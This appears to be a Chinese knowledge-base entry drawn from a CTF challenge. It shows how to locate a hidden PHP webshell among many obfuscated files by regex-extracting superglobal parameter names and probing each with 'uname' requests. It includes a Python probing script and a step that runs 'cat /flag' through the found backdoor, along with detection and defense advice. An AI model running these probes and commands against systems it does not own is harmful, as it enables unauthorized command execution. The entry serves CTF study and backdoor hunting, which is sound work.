---
id: code-analysis-source-audit-bulk-php-source-regex-superglobal-param-probe-webshell-locate
title: 海量随机命名 PHP 源码中定位隐藏 WebShell：正则匹配 $_GET/$_POST/$_REQUEST 超全局访问提取参数名 + 逐文件逐参数发 uname 请求看响应是否含 Linux
type: scenario
domain: code-analysis
path: code-analysis/static/source-audit
technique: bulk-source-regex-superglobal-param-probe-webshell-locate
tags:
- source-audit
- webshell
- backdoor-hunt
- php
- regex
- automated-probe
- incident-response
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1315
  verified_at: '2026-12-15T23:48:47+08:00'
  notes: 已对照原文（高明的黑客一题）核对：正则 $_[GEPOST]{3,4}\[.*\] 抽参数名、逐文件×参数查询 uname 判响应含 Linux、本地 php -S 跑约 40 分钟、命中后 ?参数=cat /flag，均与原文及截图一致；dedup 仅自匹配（related 候选均为 webshell 免杀/diff 排查，非同链）；无 CVE/版本、无 sources 字段、路径域一致。
url: /docs/code-analysis/static/source-audit/code-analysis-source-audit-bulk-php-source-regex-superglobal-param-probe-webshell-locate/
draft: false
kb_aliases:
- 海量源码定位隐藏 webshell
- 源码里找真正的 shell
- 正则搜索超全局变量参数名
- 源码批量找后门
- 自动探测 webshell 参数名
---

## 一句话结论

面对成百上千份随机文件名、随机变量名混淆的 PHP 源码无法人工逐份审计时，可以用正则 `\$_[GEPOST]{3,4}\[.*\]` 扫出每份文件里访问超全局变量的参数名作为候选，再脚本化地对「文件 × 参数名」逐个发 GET/POST `uname` 请求、检查响应体是否含 `Linux`，即可自动化定位真正执行命令的隐藏 WebShell 及其参数名。

## 原理

- 隐藏后门（一句话/加密马）通常通过 `$_GET['x']`、`$_POST['x']`、`$_REQUEST['x']` 等超全局数组取参，再交给 eval/assert/system 等执行；文件名和变量名虽被随机化，但「从超全局变量取参」这一行为特征必然存在。
- 正则 `\$_[GEPOST]{3,4}\[.*\]` 用字符集 `[GEPOST]{3,4}` 覆盖 `$_GET`、`$_POST` 以及 `$_REQUEST`、`$_COOKIE`、`$_SESSION`、`$_FILES` 等常见超全局名（3~4 个字符），并捕获方括号里的参数名（单/双引号字符串或变量）。
- 把 (文件名, 参数名) 作为候选：请求 `/<file>?<param>=uname`（GET）或 POST `{<param>: 'uname'}`，若响应体出现 `uname` 的预期输出 `Linux`，说明该文件确实把该参数当命令执行回显——普通文件即使含 `$_GET` 也不会执行命令，只有真后门会命中。
- 逐文件逐参数请求在文件量极大时很慢（原文本地跑约 40 分钟），所以要在本地用相同 PHP 版本部署源码副本（如 `php -S 0.0.0.0:8888`）跑探测脚本，而不是打线上目标。
- 命中后文件名与参数名即可直接用于手工命令执行（`?<参数>=cat /flag`）或菜刀/蚁剑连接。

## 触发条件

- 拿到一批源码，需要定位其中隐藏的 webshell/后门（赛题提供源码、应急排查、源码审计场景均可）；
- 后门通过超全局变量接收参数并能触发命令执行回显；
- 可对候选文件发起 HTTP 请求并观察响应（本地起服务或可访问的目标）；
- 后门的取参方式落在正则覆盖的 `$_GET/$_POST/$_REQUEST/...` 形式内（其它输入源需调整正则）。

## 利用步骤

1. 清点全部源码文件（如 `os.listdir('/var/www/html/src')`），在本地以相同 PHP 版本部署并启动服务（`php -S 0.0.0.0:8888`）。
2. 遍历文件内容，用 `re.compile(r"\$_[GEPOST]{3,4}\[.*\]")` 找到超全局访问，抽出引号里的参数名。
3. 对每个 (文件, 参数名) 组合发请求：含 GET/REQUEST 的用 `GET /<file>?<param>=uname`；含 POST 的用 `POST /<file>` body `{<param>:'uname'}`。
4. 检查响应文本是否包含 `Linux`（可换 `echo 唯一标记`/`phpinfo` 等更稳），命中即记录文件名与参数名。
5. 访问确认：`/<backdoor>.php?<param>=cat /flag` 读取目标文件，或用客户端连接后门。
6. 把结果落盘并保留脚本便于复查；若 `Linux` 判断有误报，改用唯一标记输出二次确认。

## PoC

```python
import os, re, requests

src = '/var/www/html/src'
pattern = re.compile(r"\$_[GEPOST]{3,4}\[.*\]")
for name in os.listdir(src):
    data = open(os.path.join(src, name), 'r', errors='ignore').read()
    for ret in set(pattern.findall(data)):
        action = re.findall(r"'(.*)'", ret)[0]
        try:
            if 'POST' in ret:
                r = requests.post(f'http://127.0.0.1:8888/{name}', data={action: 'uname'}, timeout=2)
            else:
                r = requests.get(f'http://127.0.0.1:8888/{name}?{action}=uname', timeout=2)
            if 'Linux' in r.text:
                print('backdoor file is:', name, 'param:', action)
        except Exception:
            pass
```

```text
# 输出示例：backdoor file is: <随机名>.php  GET: <随机参数名>
# 访问 /<随机名>.php?<参数名>=cat /flag
```

## 变体与关联

- 变体：探测命令换 `echo <唯一标记>`、`phpinfo()`，按回显特征判断；后门仅接受 POST/COOKIE 时改请求方式或参数位置；假后门可用 `$_GET` 对比「有参数名但响应不含 Linux」剔除。
- 变体：纯静态路线——grep `eval/assert/system/base64_decode/create_function`、按 mtime 排序、文件哈希/基线 diff、D盾等规则扫描。
- 关联：[[defense-incident-response-source-diff-md5-webshell-hunt]]（基线 diff/哈希找 webshell，需要干净基线）、[[code-analysis-source-audit-awd-backdoor-template-placeholder-backtick-eval-variable-include]]（源码预置后门人工审计）、[[code-analysis-source-audit-flask-view-popen-base64-backdoor]]。
- 边界：后门用请求头/固定条件触发、不通过超全局取参、源码无法运行或命令无回显时，该方法失效，需换静态审计或流量分析。

## 检测与防御

- 检测：源码中超全局变量直接进入 eval/assert/system 等危险 sink；与业务无关的随机命名 php 文件；访问日志出现随机文件名带非常规参数的小请求（含 uname 等探测命令）。
- 防御：上线前做后门排查（D盾等规则扫描 + 人工审计清单），文件完整性监控与基线管理；及时清理陌生/冗余文件；WAF 对 `?随机参数=命令` 类请求告警。
